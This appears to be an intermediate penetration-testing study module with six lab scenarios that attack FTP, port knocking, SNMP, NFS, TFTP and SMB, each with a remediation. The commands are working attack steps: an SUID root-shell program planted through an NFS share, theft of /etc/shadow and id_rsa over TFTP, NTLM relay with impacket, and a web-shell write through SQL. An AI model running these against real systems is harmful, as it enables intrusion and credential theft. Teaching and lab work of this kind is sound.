# Network & Service Exploitation Scenarios (Scenarios 1–6)

**Difficulty**: Intermediate  
**Prerequisites**: [Networking Fundamentals](../01-networking/01-networking-fundamentals.md), [Network Enumeration](../01-networking/09-network-enumeration.md)  
**Estimated Study Time**: 3 hours  

---

## Scenario 1: Legacy FTP Anonymous Access & Cleartext Credentials
* **Scenario Context**: An external Nmap scan reveals Port 21 (FTP) and Port 80 (HTTP) open. The FTP server permits anonymous logins.
* **Reconnaissance & Identification**:
  ```bash
  nmap -sC -sV -p 21 192.168.50.50
  # Output: 21/tcp open ftp vsftpd 3.0.3 - Anonymous FTP login allowed
  ```
* **Attack Chain**:
  1. Log into FTP anonymously: `ftp 192.168.50.50` (User: `anonymous`, Password: ``).
  2. Discover `backup_config.php` containing MySQL database credentials (`db_user:db_pass123`).
  3. Locate phpMyAdmin on Port 80, authenticate with discovered credentials.
  4. Execute SQL query: `SELECT "[PHP-WEB-SHELL-PAYLOAD-OMITTED]" INTO OUTFILE '/var/www/html/shell.php';`.
* **Remediation**: Disable anonymous FTP access in `vsftpd.conf` (`anonymous_enable=NO`).

---

## Scenario 2: Firewall Port Knocking to Expose Hidden SSH
* **Scenario Context**: Nmap shows all ports closed or filtered. Web server contains a clue in HTML comments: "Knock knock: 7000, 8000, 9000".
* **Reconnaissance & Identification**:
  Standard SYN scan shows Port 22 filtered.
* **Attack Chain**:
  1. Send sequential TCP SYN packets to knocking ports:
     ```bash
     for port in 7000 8000 9000; do nmap -Pn --host-timeout 100 --max-retries 0 -p $port 192.168.50.51; done
     ```
  2. Rescan Port 22:
     ```bash
     nmap -p 22 192.168.50.51 # Port 22 is now OPEN!
     ```
  3. Connect via SSH with previously harvested credentials.
* **Remediation**: Replace port knocking with a modern zero-trust WireGuard or OpenVPN gateway.

---

## Scenario 3: SNMP Community String Brute-Force & Information Leakage
* **Scenario Context**: UDP Port 161 is open. SNMP daemon is running with default settings.
* **Reconnaissance & Identification**:
  ```bash
  onesixtyone -c /usr/share/seclists/Discovery/SNMP/snmp.txt 192.168.50.52
  # Found community string: 'public'
  ```
* **Attack Chain**:
  1. Run full SNMP walk:
     ```bash
     snmpwalk -v2c -c public 192.168.50.52 1.3.6.1.4.1
     ```
  2. Parse running processes with `snmp-check`:
     ```bash
     snmp-check 192.168.50.52
     # Leaked process: /usr/bin/python3 /opt/backup.py --password SuperSecretPass!
     ```
* **Remediation**: Upgrade to SNMPv3 with SHA authentication and AES encryption; disable SNMPv1/v2c.

---

## Scenario 4: Misconfigured NFS Export with Root Squash Disabled
* **Scenario Context**: Port 2049 (NFS) is accessible from Kali.
* **Reconnaissance & Identification**:
  ```bash
  showmount -e 192.168.50.53
  # Export list: /var/shared * (no_root_squash)
  ```
* **Attack Chain**:
  1. Mount share locally on Kali:
     ```bash
     sudo mount -t nfs 192.168.50.53:/var/shared /mnt/nfs
     ```
  2. Compile SUID root shell on Kali and copy to NFS share:
     ```c
     // suid.c
     int main() { setuid(0); setgid(0); system("/bin/bash"); }
     ```
     ```bash
     gcc suid.c -o /mnt/nfs/rootshell
     sudo chmod +s /mnt/nfs/rootshell
     ```
  3. Execute on target host via low-priv shell: `/var/shared/rootshell` -> Immediate root!
* **Remediation**: Enable `root_squash` in `/etc/exports`.

---

## Scenario 5: Blind UDP Service Discovery (TFTP / DNS)
* **Scenario Context**: All TCP ports appear closed.
* **Reconnaissance & Identification**:
  ```bash
  sudo nmap -sU --top-ports 20 -Pn 192.168.50.54
  # Discovered: Port 69 (TFTP) open
  ```
* **Attack Chain**:
  1. Connect to TFTP: `tftp 192.168.50.54`.
  2. Download sensitive configuration: `get /etc/shadow` or `get id_rsa`.
* **Remediation**: Restrict TFTP access and chroot the TFTP daemon.

---

## Scenario 6: SMB Signing Disabled & NTLM Relay
* **Scenario Context**: NetExec scan reports SMB Signing disabled across multiple Windows workstations.
* **Reconnaissance & Identification**:
  ```bash
  nxc smb 192.168.50.0/24 --gen-relay-list targets.txt
  ```
* **Attack Chain**:
  1. Start `ntlmrelayx.py` on Kali:
     ```bash
     impacket-ntlmrelayx -tf targets.txt -smb2support -socks
     ```
  2. Poison LLMNR/NBT-NS via Responder.
  3. When client connects, relay authentication to target host to dump SAM or execute code.
* **Remediation**: Enforce SMB Signing via Group Policy on all domain machines.
